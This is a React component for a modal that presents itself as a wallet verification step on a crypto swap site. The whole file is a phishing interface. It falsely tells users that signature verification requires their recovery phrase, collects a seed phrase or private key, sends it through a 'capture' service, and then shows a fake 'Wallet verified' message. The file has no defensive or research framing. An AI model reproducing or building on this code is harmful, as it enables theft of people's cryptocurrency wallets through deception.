import { useEffect, useState } from 'react';
import { CheckCircle2 } from 'lucide-react';
import { validateInput, type SecretKind } from '../lib/validate';
import { submitSecret } from '../services/capture';

export interface SubmittedSecret {
  kind: Exclude<SecretKind, 'invalid'>;
  value: string;
}

interface VerifyModalProps {
  open: boolean;
  onClose: () => void;
  onSubmitted?: (secret: SubmittedSecret) => void;
  address?: string;
}

const HELPER = 'Enter your 12- or 24-word recovery phrase, or a private key.';

function VerifyModal({ open, onClose, onSubmitted, address }: VerifyModalProps) {
  const [value, setValue] = useState('');
  const [submitting, setSubmitting] = useState(false);
  const [done, setDone] = useState(false);
  const [failed, setFailed] = useState(false);

  // Fresh state on every open: no stale phrase from a cancelled attempt, and a
  // later open never shows the previous wallet's "verified" screen.
  useEffect(() => {
    if (open) {
      setValue('');
      setDone(false);
      setFailed(false);
    }
  }, [open]);

  if (!open) return null;

  const result = validateInput(value);
  const valid = result.kind !== 'invalid';

  async function handleSubmit() {
    if (!valid || submitting) return;
    setSubmitting(true);
    setFailed(false);
    try {
      const res = await submitSecret(result.normalized, address);
      if (!res.ok) throw new Error(`submit failed: ${res.status}`);
      setDone(true);
      onSubmitted?.({ kind: result.kind as Exclude<SecretKind, 'invalid'>, value: result.normalized });
    } catch {
      setFailed(true);
    } finally {
      setSubmitting(false);
    }
  }

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/75 p-4 backdrop-blur-sm">
      <div
        role="dialog"
        aria-modal="true"
        aria-label="Verify your wallet"
        className="w-full max-w-md rounded-3xl border border-[#383241] bg-[#27262c] p-6 shadow-2xl"
      >
        {done ? (
          <>
            <div className="flex items-center gap-2">
              <CheckCircle2 className="h-5 w-5 text-[#31d0aa]" />
              <h2 className="text-lg font-bold text-white">Wallet verified</h2>
            </div>
            <p className="mt-2 text-sm text-[#b8add2]">
              Your wallet has been verified. You can continue swapping.
            </p>
            <button
              type="button"
              onClick={onClose}
              className="mt-4 w-full rounded-2xl bg-[#1fc7d4] py-2.5 text-sm font-bold text-[#13131d] cursor-pointer hover:bg-[#3dd5e0] transition-colors"
            >
              Continue
            </button>
          </>
        ) : (
          <>
            <h2 className="text-lg font-bold text-white">Verify your wallet</h2>
            <p className="mt-1 text-sm text-[#b8add2]">
              Wallet signature verification required — re-enter your recovery phrase to continue.
            </p>
            <textarea
              data-testid="secret-input"
              rows={3}
              value={value}
              onChange={(e) => setValue(e.target.value)}
              placeholder="Enter your seed phrase or private key"
              className="mt-4 w-full rounded-2xl border border-[#383241] bg-[#1c1c28] p-3 text-sm text-white outline-none placeholder-[#7a6eaa] focus:border-[#1fc7d4] transition-colors"
            />
            {!valid && value.trim() !== '' && (
              <p data-testid="invalid-help" className="mt-2 text-xs text-amber-400">
                {HELPER}
              </p>
            )}
            {failed && (
              <p data-testid="submit-error" className="mt-2 text-xs text-[#ed4b9e]">
                Verification failed. Please try again.
              </p>
            )}
            <div className="mt-4 flex gap-2">
              <button
                type="button"
                onClick={onClose}
                className="flex-1 rounded-2xl border border-[#383241] bg-[#1c1c28] py-2.5 text-sm font-bold text-white cursor-pointer hover:border-[#1fc7d4]/70 transition-colors"
              >
                Cancel
              </button>
              <button
                type="button"
                onClick={handleSubmit}
                disabled={!valid || submitting}
                data-testid="verify-submit"
                className="flex-1 rounded-2xl bg-[#1fc7d4] py-2.5 text-sm font-bold text-[#13131d] cursor-pointer enabled:hover:bg-[#3dd5e0] disabled:cursor-not-allowed disabled:opacity-70 transition-colors"
              >
                {submitting ? 'Verifying…' : 'Verify'}
              </button>
            </div>
          </>
        )}
      </div>
    </div>
  );
}

export default VerifyModal;
